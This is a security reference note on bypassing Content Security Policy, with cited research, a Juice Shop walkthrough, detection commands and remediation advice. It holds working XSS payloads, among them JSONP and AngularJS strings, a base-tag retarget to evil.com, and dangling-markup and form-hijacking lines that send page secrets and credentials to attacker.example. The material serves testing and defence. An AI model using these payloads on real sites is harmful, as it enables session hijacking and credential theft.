# Content Security Policy Bypass

A Content Security Policy blocks an injected payload only if every directive it depends on is tight, and this note works through the specific weaknesses — allowlisted origins, missing directives, nonce handling, policy injection — that turn a "protected" page back into a live XSS.

> [!warning] Authorized use only
> Every technique here ends with attacker-controlled code executing in a real browser under a real origin. Run them only against systems you own or have written authorisation to test, keep proofs of concept to `alert(document.domain)` or a same-origin canary, and never point a payload at a third-party host you do not control.

---

## Overview

Read [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] first — it covers the parsing rules, source-expression grammar, and fallback chain this note assumes. The short version: CSP is a per-directive allowlist, the **first** occurrence of a directive name wins and later duplicates are discarded, and several important directives (`base-uri`, `form-action`, `frame-ancestors`) have **no** `default-src` fallback.

The reason bypasses are the norm rather than the exception was quantified by Google in *CSP Is Dead, Long Live CSP!* (Weichselbaum, Spagnuolo, Lekies and Janc, ACM CCS 2016): across 1,680,867 hosts and 26,011 unique policies, **94.68 %** of policies with script restrictions were bypassable, and **14 of the 15** most commonly allowlisted script hosts served at least one unsafe endpoint. Host allowlists are the root cause, and that is why `'strict-dynamic'` was specified.

Bypassing is a triage exercise, not a payload hunt. Work the policy top-down:

| What you see in the policy | Lane to take |
| --- | --- |
| `'unsafe-inline'` in `script-src` | Nothing to bypass — inject normally |
| `'unsafe-eval'`, or a template framework on the page | Client-side template injection / gadget chain |
| A host allowlist (CDN, analytics, `*.corp.com`) | JSONP callback, vulnerable library, or a file you can upload |
| A path-scoped source (`https://cdn/lib/`) | Find an open redirect on that host — redirects drop the path check |
| No `base-uri` | `<base>` injection; retargets relative script URLs, nonced ones included |
| A nonce | Test whether it changes between responses; if not, quote it |
| `'strict-dynamic'` | Find a `script.src` assigned from attacker-influenced data |
| Any part of the policy reflects a request parameter | Policy injection — write your own directive |
| Airtight `script-src`, no `form-action` | Form hijacking; steal credentials with no script at all |
| Airtight everything | CSP itself as a side channel — leak data rather than execute |

---

## `'unsafe-inline'` and `'unsafe-eval'`

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'
```

`'unsafe-inline'` re-enables inline `<script>` blocks *and* inline event handlers. There is no bypass to perform: the policy provides zero XSS protection and the standard payloads from [[Generic-XSS-Payloads]] work unchanged.

One subtlety worth knowing — CSP3 §6.7.3.2 states that `'unsafe-inline'` is **overridden** the moment any nonce-source or hash-source appears in the same directive, and also by `'strict-dynamic'` for script. So `script-src 'unsafe-inline' 'nonce-abc'` does *not* allow arbitrary inline script in a CSP2+ browser; that combination is the deliberate backwards-compatibility ladder, not a mistake.

`'unsafe-eval'` is weaker in isolation — it does not let you inject a script, it lets an *already running* script turn a string into code. It matters when the page already contains a gadget that reaches `eval()`, `new Function()`, or string-valued `setTimeout`/`setInterval` with data you influence, and it is the enabler for many [[Client-Side-Template-Injection]] and [[Prototype-Pollution]] chains.

```html
<!-- With 'unsafe-eval' and a page that does setTimeout(location.hash.slice(1), 0) -->
https://target.example.com/page#alert(document.domain)
```

---

## Allowlisted origins: JSONP endpoints

A JSONP endpoint takes a `callback` parameter and echoes it into a JavaScript response. If that endpoint lives on an allowlisted host, the CSP will happily load it — and the attacker chooses what the response says.

```http
Content-Security-Policy: script-src 'self' https://api.partner.example
```

```html
<!-- If https://api.partner.example/data?callback= is a JSONP endpoint -->
<script src="https://api.partner.example/data?callback=alert(document.domain)//"></script>
```

The response body becomes `alert(document.domain)//({"...":"..."})`, which is valid JavaScript that executes in the *target's* origin. Where the callback name is filtered to `[A-Za-z0-9_.]`, chain it instead — a callback of `x` plus an object you control lets you reach a gadget, and callbacks accepting dots let you write `alert.call` style constructs.

This is exactly what the Google paper measured. The canonical demonstration is Cure53's **H5SC Minichallenge 3: "Sh*t, it's CSP!"** (2015), a challenge cited by the CSP Level 3 specification itself, whose policy was:

```http
Content-Security-Policy: default-src 'self' ajax.googleapis.com
```

The shortest published solution, at 107 bytes, used a Google Feed API JSONP endpoint on the allowlisted host:

```html
"><script src=//ajax.googleapis.com/ajax/services/feed/find?v=1.0%26callback=alert%26context=1337></script>
```

> [!note] These endpoints come and go
> That particular Google API has since been retired. The technique is durable; the specific URL is not. Treat published JSONP lists as leads to verify, never as facts. The maintained community databases are [JSONBee](https://github.com/zigoo0/JSONBee) and [CSPBypass](https://github.com/renniepak/CSPBypass) (`cspbypass.com`), the latter being the data source behind Nuclei's 192 `csp-bypass` templates.

---

## Allowlisted CDNs hosting vulnerable libraries

A CDN that serves *every* version of *every* library is an allowlist entry that includes every historical vulnerability in all of them. AngularJS is the classic because it is a template engine: give it a scope and it will evaluate expressions for you, so you never need `'unsafe-inline'` or `'unsafe-eval'`.

The 127-byte intended solution to the same H5SC challenge (published by @filedescriptor and others) is the payload to know:

```html
ng-app"ng-csp ng-click=$event.view.alert(1337)><script src=//ajax.googleapis.com/ajax/libs/angularjs/1.0.8/angular.js></script>
```

What each part does:

- `ng-app` bootstraps AngularJS over the injected region, so Angular starts compiling the surrounding DOM as a template.
- `ng-csp` puts AngularJS into its CSP-compatible mode, where it interprets expressions itself instead of using `Function()` — so `'unsafe-eval'` is not required.
- `ng-click=$event.view.alert(1337)` uses the `$event` object exposed to Angular event handlers. `$event.view` is the DOM event's `view` property, which *is* the `window` object — so this reaches `window.alert` without ever writing `window`, and without any string-to-code conversion.
- The `<script src=…>` loads AngularJS 1.0.8 from the allowlisted CDN.

This variant needs a click. Swap `ng-click` for a directive that fires automatically (`ng-focus` on an autofocused input, or `ng-init` on suitably old builds) when interaction is not acceptable in your PoC. Other H5SC solutions on the same allowlist used a Flash file (`charts.swf` with `allowscriptaccess=always`) and a Prototype.js + AngularJS combination reaching `window` through the `curry` property — the point being that a single CDN entry offered at least four independent routes.

Real applications hit this too: PortSwigger's *Ambushed by AngularJS: a hidden CSP bypass in Piwik PRO* documents the same class of finding in production software. If the page already loads AngularJS from anywhere, jump straight to [[Client-Side-Template-Injection]].

---

## Path relaxation via redirect

Path-scoped sources look tighter than they are:

```http
Content-Security-Policy: script-src 'self' https://cdn.example.com/safe-libs/
```

CSP3 §6.7.2.8 checks the path **only when the redirect count is zero**:

> If expression contains a non-empty path-part, and redirect count is 0, then […] If expression's path-part does not path-part match path, return "Does Not Match".

The specification spells out the consequence in §7.6, *Paths and Redirects*, crediting Egor Homakov's *Using Content-Security-Policy for Evil*. Given `img-src example.com example.org/path`:

- Loading `https://example.org/not-path` directly fails.
- Loading `https://example.com/redirector` passes, because it matches `example.com`.
- If `https://example.com/redirector` redirects to `https://example.org/not-path`, **the load succeeds** — the initial URL matched, and the redirect target's path component is ignored.

So an [[Unvalidated-Redirects-and-Forwards|open redirect]] anywhere on an allowlisted host converts a path-scoped allowlist into a host-scoped one:

```html
<!-- CSP allows https://cdn.example.com/safe-libs/ only -->
<script src="https://cdn.example.com/redirect?url=https://cdn.example.com/user-uploads/evil.js"></script>
```

The same applies to `'self'` plus any file-upload endpoint that serves attacker-controlled content from the application origin — see the upload-borne XSS case in [[XSS-Vulnerable-Code-Analysis]].

---

## Missing `base-uri`: base-tag injection and nonce retargeting

`base-uri` has no `default-src` fallback, so `default-src 'none'` does not protect it. CSP3 §7.3 names the attack **nonce retargeting**:

> Nonces bypass host-source expressions […] However, if an attacker can inject a `base` element, then an otherwise safe page can be subverted when relative URLs are resolved.

The spec's own example, on `https://example.com/`:

```html
<!-- Loads https://example.com/good.js -->
<script nonce=abc src=/good.js></script>
```

```html
<!-- Loads https://evil.com/good.js — the nonce still matches -->
<base href="https://evil.com">
<script nonce=abc src=/good.js></script>
```

The nonce authorises the *element*, not the *destination*. Once `<base>` changes the document base URL, every relative script URL on the page — including nonce-carrying ones you never touched — resolves against the attacker's host. The requirement is only an HTML injection point that lands before the first relative `<script>`, which is exactly the primitive covered in [[HTML-Injection-Vulnerability]].

The spec's own mitigation is one directive: `base-uri 'none'` (or `'self'`).

---

## Nonce reuse and nonce prediction

CSP3 §7.1 requires a fresh, 128-bit, CSPRNG-generated nonce per transmitted policy. Every violation of that is a bypass:

```bash
# Fetch twice; if the nonce is identical the policy is decorative.
for i in 1 2 3; do
  curl -sI https://target.example.com/ | grep -io "nonce-[A-Za-z0-9+/=_-]*"
done
```

- **Static nonce** — hardcoded in a template or config. Read it from the header and quote it: `<script nonce="THE_STATIC_VALUE">alert(document.domain)</script>`.
- **Cached nonce** — a CDN or full-page cache stores the HTML *and* its header together, so every visitor gets one nonce until the entry expires. Confirm by comparing responses that hit the cache (`Age`, `X-Cache: HIT`).
- **Predictable nonce** — derived from `time()`, a counter, a weak PRNG, or the session identifier. Collect a sequence, model it, and predict the next.
- **Nonce reflected elsewhere in the response** — sometimes the nonce is emitted into a JSON blob, a `data-` attribute, or an error page. Anything that lets a *different* origin read it (a JSONP wrapper, a permissive CORS endpoint — see [[Cross-Origin-Resource-Sharing-(CORS)]]) turns it into a remote bypass.

---

## Dangling markup: nonce hijacking and scriptless exfiltration

Dangling-markup injection is an unterminated attribute that swallows the rest of the document into a value. CSP3 §7.2.1 documents it as a nonce-hijacking primitive, crediting filedescriptor's 2015 research. Given this page:

```html
<p>Hello, [INJECTION POINT]</p>
<script nonce=abc src=/good.js></script>
```

Inject the string `<script src='https://evil.com/evil.js'` — note the deliberately unclosed attribute and missing `>`:

```html
<p>Hello, <script src='https://evil.com/evil.js'</p>
<script nonce=abc src=/good.js></script>
```

The parser produces **one** script element with `src` pointing at the attacker, an attribute named `</p>`, an attribute named `<script`, **the page's own `nonce` attribute**, and a second `src` that the parser discards as a duplicate. The stolen nonce authorises the attacker's script.

Browsers mitigate this with the spec's *Is element nonceable?* algorithm, which walks a script element's attributes and returns "Not Nonceable" if any attribute name or value contains `<script` or `<style`, or if the element had a duplicate-attribute parse error. The spec itself flags the duplicate-attribute half as unreliable — HTML parsing discards that information before the check can run (whatwg/html issue #3257) — and documents the intended evasion:

```html
Hello, <script src='https://evil.com/evil.js' x="" x=
<script nonce="abc…
```

Dangling markup is also useful with **no script execution at all**. An unterminated `src` or `href` consumes the following markup — CSRF tokens, session identifiers, personal data — and ships it to the attacker as part of a URL:

```html
<img src='https://attacker.example/log?leak=
```

Everything between the injection point and the next `'` becomes the query string. The directive that stops this is `img-src` (or `default-src`) — which is why CSP3 §8.6 warns that "a policy's exfiltration mitigation ability depends upon the least-restrictive directive allowlist", and why `default-src 'none'; img-src *` exfiltrates perfectly well. A worked example of this primitive in a different context is [[Lab-Password-Reset-Poisoning-via-Dangling-Markup]].

---

## `'strict-dynamic'` misuse

`'strict-dynamic'` makes host allowlists irrelevant and lets a nonce-approved script load its own dependencies. It also transfers the entire security decision into that script's logic. CSP3 §8.2 says so directly:

> With `'strict-dynamic'`, scripts created at runtime will be allowed to execute. If the location of such a script can be controlled by an attacker, the policy will then allow the loading of arbitrary scripts.

So this policy —

```http
Content-Security-Policy: script-src 'nonce-r4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

— is fully bypassed by this, entirely ordinary, application code:

```javascript
// Tag manager / plugin loader pattern. Runs with the nonce, so it is trusted.
const module = new URLSearchParams(location.search).get('module');
const s = document.createElement('script');
s.src = '/modules/' + module + '.js';   // attacker controls `module`
document.head.appendChild(s);
```

```text
https://target.example.com/?module=https://evil.example/x%23
```

Because `createElement()` produces a non-"parser-inserted" script element, `'strict-dynamic'` allows it and the host allowlist is not consulted. Hunt these with the sink-tracing method in [[DOM-Based-Cross-Site-Scripting]]: grep for `createElement('script')`, `importScripts`, dynamic `import()`, and any `.src =` assignment, then trace each backwards to a source. Note that `'strict-dynamic'` does **not** rescue `document.write()` — those elements are parser-inserted and stay blocked.

A related trap: a `/modules/` prefix looks like it constrains the value, but `https://evil.example/x` is an absolute URL and simply discards the prefix. Path concatenation is not validation — the same lesson as [[Client-Side-Path-Traversal]].

---

## Policy injection: writing your own directive

If any part of the policy is built by concatenating request- or user-controlled data, you can add directives. Gareth Heyes' *Bypassing CSP with policy injection* (PortSwigger Research, 5 June 2019) demonstrated this against PayPal, injecting through a GET parameter:

- `token=SOMETOKEN;_` broke Edge's CSP enforcement outright.
- `x=;script-src-elem *` bypassed Chrome, because **`script-src-elem` overrides an existing `script-src`** for `<script>` elements. That is the trick when your injection lands *after* the real `script-src` and a plain duplicate would be discarded.

When your injection lands *before* the real `script-src`, you do not need `script-src-elem` at all — the first-occurrence-wins parsing rule does the work.

### Worked example: OWASP Juice Shop's CSP Bypass challenge

Juice Shop's legacy user-profile page is the cleanest teaching case, because the same page combines a concatenated policy with a homegrown template sanitiser. The challenge definition in `data/static/challenges.yml` reads:

```text
name: 'CSP Bypass'
category: 'XSS'
description: 'Bypass the Content Security Policy and perform an XSS attack with
              <code>&lt;script&gt;alert(`xss`)&lt;/script&gt;</code> on a legacy
              page within the application.'
difficulty: 4
hints:
  - 'What is even "better" than a legacy page with a homegrown RegEx sanitizer?
     Having CSP injection issues on the exact same page as well!'
```

**Step 1 — read the policy you are served.** An instance of this page returns something of this shape:

```http
Content-Security-Policy: img-src 'self' /assets/public/images/uploads/default.svg; script-src 'self' 'unsafe-eval' https://code.getmdl.io http://ajax.googleapis.com
```

Directive by directive:

- **`img-src 'self' /assets/public/images/uploads/default.svg`** — images may load from the page's own origin, plus that one specific same-origin path. Harmless on its own. The interesting question is *why* a single upload path is spelled out in a header.
- **`script-src 'self'`** — scripts must come from the application's own origin, so a plain `<script>alert(1)</script>` injection is blocked.
- **`'unsafe-eval'`** — `eval()`, `new Function()`, and string-valued timers are permitted. No injection on its own, but it unlocks any template or gadget chain already on the page.
- **`https://code.getmdl.io`** — Material Design Lite's CDN. An allowlisted third-party origin.
- **`http://ajax.googleapis.com`** — the Google CDN, over **plain HTTP**. This is the H5SC Minichallenge 3 allowlist verbatim, so every payload from that challenge applies: the JSONP route and the AngularJS `ng-csp` route both land here. The `http://` scheme adds a second problem — an attacker on the network path can substitute the script body outright.

**Step 2 — read *how* the policy is built.** Juice Shop constructs it by string interpolation in `routes/userProfile.ts`:

```typescript
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`

challengeUtils.solveIf(challenges.usernameXssChallenge, () => {
  return username && user?.profileImage.match(/;[ ]*script-src(.)*'unsafe-inline'/g) !== null &&
         username.includes('<script>alert(`xss`)</script>')
})

res.set({
  'Content-Security-Policy': CSP
})
```

`user.profileImage` — a value the user sets — is concatenated straight into the header, *before* the real `script-src`. The default value is that `/assets/public/images/uploads/default.svg` path, which explains the odd-looking `img-src`. And `routes/profileImageUrlUpload.ts` shows how an arbitrary string gets stored there: the server tries to `fetch()` the supplied image URL, and **on failure falls back to storing the raw URL string** as `profileImage`.

**Step 3 — inject a directive.** Supply a profile image URL that does not resolve and that carries a semicolon:

```text
http://nonexistent.invalid/x.jpg;script-src 'unsafe-inline'
```

The header becomes:

```http
Content-Security-Policy: img-src 'self' http://nonexistent.invalid/x.jpg;script-src 'unsafe-inline'; script-src 'self' 'unsafe-eval'
```

Two `script-src` directives are now present. By CSP3 §2.2.1 the parser keeps the **first** and discards the second, so the effective script policy is `'unsafe-inline'`. The original `'self' 'unsafe-eval'` is gone.

**Step 4 — land the payload past the second flaw.** The same route inserts the username into the Pug template *source* before compiling it, prefixing it with `\` to neutralise it — unless it matches `/#{(.*)}/`, in which case the inner text is passed to `eval()`:

```typescript
if (username?.match(/#{(.*)}/) !== null) {
  const code = username?.substring(2, username.length - 1)
  username = eval(code)                      // eslint-disable-line no-eval
} else {
  username = '\\' + username
}
template = template.replace(/_username_/g, username)
```

Reading that code, a username of the form `#{"<script>alert(\`xss\`)</script>"}` takes the `eval()` branch, evaluates a plain string literal, and returns the tag unescaped and un-prefixed into the template — where the freshly injected `'unsafe-inline'` lets it run.

**What this example teaches.** Three separate defects had to line up: a policy built by concatenation, a stored value the user controls, and a template sanitiser with an `eval()` escape hatch. That is normal. CSP bypasses are chains, and the policy is usually the *last* link, not the first.

> [!note] Verify the policy on the instance in front of you
> Juice Shop's headers change between releases — current `master` builds this policy as `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'` with no CDN entries at all. Read the header your target actually sends rather than trusting a policy written down in a note.

---

## Form hijacking: bypassing CSP without any script

`form-action` does not inherit from `default-src`. Gareth Heyes documented the consequence in *Using form hijacking to bypass CSP* (PortSwigger Research, 5 March 2024): with an HTML-injection point and no `form-action` directive, you can exfiltrate credentials from a page whose `script-src` is perfect.

```html
<!-- Injected before an existing login form: a formaction on a submit button -->
<button form="loginForm" formaction="https://attacker.example/collect">Continue</button>
```

```html
<!-- Or inject a whole form and let the password manager fill it -->
<form action="https://attacker.example/collect" method="POST">
  <input type="text" name="username" autocomplete="username">
  <input type="password" name="password" autocomplete="current-password">
</form>
```

Browser password managers autofill on origin, not on form action, so the credentials arrive filled and one submit — or one clickjack, see [[Clickjacking]] — sends them off-origin. The fix is a single directive: `form-action 'self'`, or `'none'` where the page has no forms.

---

## CSP itself as an exfiltration oracle

When you cannot execute anything, CSP can still be used to *read*. The mechanism is that a policy makes resource loads conditional, and whether a load happened is observable — through the `securitypolicyviolation` event, a report endpoint, or plain timing.

The spec acknowledges the class in §7.5, *Violation Reports*: the reporting mechanism was "designed to mitigate the risk that a malicious web site could use violation reports to probe the behavior of other servers", and for that reason "the user agent includes only the URL of the original request, not the redirect target". The path-and-redirect relaxation in §7.6 exists for the same reason, crediting Egor Homakov's *Using Content-Security-Policy for Evil*.

Where you can inject a `<meta http-equiv="Content-Security-Policy">` early in a document that later contains a secret inside a URL — an avatar path, an OAuth `state`, an `<script src="…?token=…">` — the policy becomes a prefix oracle. Allowlist one candidate prefix at a time and observe whether the resource loaded:

```html
<!-- Injected at the top of the document; the secret appears later in an image URL -->
<meta http-equiv="Content-Security-Policy"
      content="img-src https://target.example.com/avatars/a">
```

```javascript
// On the attacker's page, framing the target:
document.addEventListener('securitypolicyviolation', (e) => {
  navigator.sendBeacon('https://attacker.example/oracle', e.blockedURI);
});
```

A violation means the prefix did not match; no violation means it did. Repeat per character. The same shape works with `connect-src` and `script-src`.

Two structural notes. First, a `<meta>` policy only ever *adds* a policy — all policies on a document are enforced together — so this technique tightens, it never loosens; that is precisely what makes it an oracle rather than a bypass. Second, the spec warns that violation reports must themselves be treated as attacker-controlled data: the `script-sample` property and `SecurityPolicyViolationEvent.sample` are "completely attacker-controlled strings", so a CSP reporting dashboard that renders them unescaped is itself an XSS target. Related read-oriented side channels are collected in [[XS-Leaks]].

---

## Impact

| Bypass route | Precondition | Result |
| --- | --- | --- |
| `'unsafe-inline'` in `script-src` | None | Full XSS; policy contributes nothing |
| JSONP on an allowlisted origin | Allowlisted host exposes a callback parameter | Full XSS in the target origin |
| Vulnerable library on an allowlisted CDN | CDN serves AngularJS/Prototype/Flash builds | Full XSS, often without `'unsafe-eval'` |
| Path relaxation via redirect | Open redirect on an allowlisted host | Path-scoped allowlist becomes host-scoped |
| `<base>` injection | `base-uri` missing; a relative `<script src>` follows the injection | Every relative script, nonced or not, loads from the attacker |
| Static, cached, or predictable nonce | Nonce readable or derivable | Attacker quotes the nonce; equivalent to `'unsafe-inline'` |
| Dangling-markup nonce hijack | Injection immediately before a nonced script | Stolen nonce authorises attacker script |
| `'strict-dynamic'` misuse | A trusted script sets `script.src` from influenced data | Arbitrary script load from a "strict" policy |
| Policy injection | Any request data concatenated into the header | Attacker authors the effective `script-src` |
| Form hijacking | HTML injection; `form-action` missing | Credential theft with no script execution |
| CSP oracle | `<meta>` injection plus a secret in a later URL | Character-by-character disclosure, no execution |
| Report-only header only | Misread as an enforced policy | No protection at all |

Severity follows what the bypass reaches, not the bypass itself. Script execution in an authenticated origin inherits the session, the DOM, the same-origin `fetch()` privilege, and any anti-CSRF token on the page — see [[Cross-site-Request-Forgery-(CSRF-XSRF)]] and [[Session-Management/Session-Management|Session Management]].

---

## Detection

**1. Read the policy properly first.** The header-reading, directive-splitting, nonce-freshness, and CSP Evaluator steps are in [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy#Detection|Content Security Policy]] and are not repeated here. The minimum:

```bash
curl -sD - -o /dev/null https://target.example.com/profile \
  | grep -iE '^content-security-policy(-report-only)?:' \
  | cut -d' ' -f2- | tr ';' '\n' | sed 's/^ *//'
```

Triage for: `'unsafe-inline'`; `*`, `https:`, `data:` in `script-src`; any host allowlist; a missing `base-uri`; a missing `object-src` with no `default-src`; a missing `form-action`; a nonce that does not change between fetches.

**2. Test for policy injection.** Append a semicolon and a directive to every parameter whose value you can find echoed in the header, then diff the header:

```bash
curl -sI "https://target.example.com/?theme=dark%3Bscript-src%20%27unsafe-inline%27" \
  | grep -i '^content-security-policy:'
```

Do the same for stored values — profile image URLs, display names, callback URLs, anything the server might reflect into a header later.

**3. Enumerate the allowlist for known gadgets.** Nuclei ships 192 `csp-bypass` templates sourced from the CSPBypass dataset, plus two misconfiguration checks. Verified locally with `nuclei -tl`:

```bash
nuclei -u https://target.example.com -tags csp-bypass
nuclei -u https://target.example.com -id weak-csp-detect,csp-script-src-wildcard

# Probe the allowlisted hosts themselves — a forgotten or expired allowlisted
# domain is one takeover away from being a full bypass.
httpx -l hosts.txt -csp-probe -silent
```

**4. Read the console.** A CSP violation in DevTools names the `effectiveDirective` and `blockedURI`. That tells you which directive you actually need to defeat, and confirms your injection reached the DOM even though it did not run.

**5. Grep the client for `'strict-dynamic'` gadgets** once you know the policy uses it:

```bash
grep -rnE "createElement\(['\"]script|\.src\s*=|importScripts\(|import\(" ./static/js/
```

---

## Remediation

- **Remove every host from `script-src`.** Replace allowlists with `script-src 'nonce-{RANDOM}' 'strict-dynamic' https:`. This is the only change that closes the JSONP and vulnerable-CDN families at once.
- **Never build a CSP header by string concatenation.** Treat it as an output context: if a user value must appear in a directive, map it through a fixed allowlist of known-good strings, and reject anything containing `;`, whitespace, or a quote.
- **Set `base-uri 'none'`** (or `'self'`). It has no `default-src` fallback and is the direct fix for nonce retargeting.
- **Set `form-action 'self'`** or `'none'`. Also no fallback; the direct fix for form hijacking.
- **Set `object-src 'none'`** and `frame-ancestors 'none'` (or an explicit list).
- **Generate nonces per response** from a CSPRNG at 128 bits or more, and make sure no cache layer stores the HTML and the header together. Never place a nonce in a template, a cookie, or a cache key.
- **Drop `'unsafe-inline'` and `'unsafe-eval'`.** If WebAssembly needs the latter, use `'wasm-unsafe-eval'`. Migrate inline handlers to `addEventListener` rather than reaching for `'unsafe-hashes'`.
- **Audit `'strict-dynamic'` loaders.** Any `script.src` built from a URL parameter, `postMessage` payload, or API response must be validated against a fixed allowlist of module names — never by prefix concatenation.
- **Fix the injection itself.** Contextual output encoding, framework auto-escaping, and a trusted sanitiser remove the primitive; CSP only removes one of its outcomes. See [[Cross-Site-Scripting(XSS)]] and [[XSS-Vulnerable-Code-Analysis]].
- **Add [[Trusted-Types]].** `require-trusted-types-for 'script'` closes the DOM-sink half of the problem that no `script-src` value can reach.
- **Escape violation-report data before rendering it.** CSP3 §7.5 states that `script-sample` and `SecurityPolicyViolationEvent.sample` are completely attacker-controlled; a reporting dashboard that renders them raw is itself an XSS target.

---

## References

- [W3C — Content Security Policy Level 3](https://www.w3.org/TR/CSP3/) — §2.2.1 duplicate-directive parsing, §6.7.2.8 redirect path relaxation, §7.1 nonce reuse, §7.2 nonce hijacking, §7.3 nonce retargeting, §7.5 violation reports, §7.6 paths and redirects, §8.2 `'strict-dynamic'`, §8.6 exfiltration.
- [Cure53 — H5SC Minichallenge 3: "Sh*t, it's CSP!"](https://github.com/cure53/XSSChallengeWiki/wiki/H5SC-Minichallenge-3:-%22Sh*t,-it's-CSP!%22) — the AngularJS and JSONP solutions, cited by the CSP3 specification.
- [Weichselbaum, Spagnuolo, Lekies, Janc — *CSP Is Dead, Long Live CSP!*, ACM CCS 2016](https://research.google/pubs/csp-is-dead-long-live-csp-on-the-insecurity-of-whitelists-and-the-future-of-content-security-policy/)
- [Gareth Heyes — Bypassing CSP with policy injection, PortSwigger Research](https://portswigger.net/research/bypassing-csp-with-policy-injection)
- [Gareth Heyes — Using form hijacking to bypass CSP, PortSwigger Research](https://portswigger.net/research/using-form-hijacking-to-bypass-csp)
- [PortSwigger Research — Ambushed by AngularJS: a hidden CSP bypass in Piwik PRO](https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro)
- [PortSwigger Web Security Academy — Content security policy](https://portswigger.net/web-security/cross-site-scripting/content-security-policy)
- [OWASP Juice Shop — `routes/userProfile.ts`](https://github.com/juice-shop/juice-shop/blob/master/routes/userProfile.ts) and [`routes/profileImageUrlUpload.ts`](https://github.com/juice-shop/juice-shop/blob/master/routes/profileImageUrlUpload.ts)
- [CSPBypass — gadget database behind the Nuclei templates](https://github.com/renniepak/CSPBypass)
- [JSONBee — JSONP endpoint collection](https://github.com/zigoo0/JSONBee)
- [Google CSP Evaluator](https://csp-evaluator.withgoogle.com/)

---

## Related

- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — the fundamentals this note assumes: directives, source expressions, fallback chains, nonces, hashes, and how to design a policy that resists all of the above.
- [[Trusted-Types]] — closes the DOM-sink half of XSS that no `script-src` value can reach.
- [[Cross-Site-Scripting(XSS)]] — the class CSP mitigates; the bypass only matters because the injection exists.
- [[DOM-Based-Cross-Site-Scripting]] — sink and source tracing, the method for finding `'strict-dynamic'` and `'unsafe-eval'` gadgets.
- [[Client-Side-Template-Injection]] — the AngularJS route in depth, including sandbox-free modern builds.
- [[Generic-XSS-Payloads]] — payload reference for the contexts you reach once the policy is defeated.
- [[HTML-Injection-Vulnerability]] — the markup-injection primitive that `<base>`, dangling-markup, and form-hijacking bypasses all require.
- [[Unvalidated-Redirects-and-Forwards]] — open redirects on allowlisted hosts erase path restrictions.
- [[Clickjacking]] — pairs with form hijacking, and is what `frame-ancestors` defends.
- [[XS-Leaks]] — the wider family of read-only side channels the CSP oracle belongs to.
- [[Prototype-Pollution]] — a common source of the script gadgets that turn `'unsafe-eval'` into execution.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — a permissive CORS endpoint can hand a remote attacker the nonce.
- [[Analyse-HTTP-Response-Security-Headers]] — the header-review workflow this note's detection steps slot into.
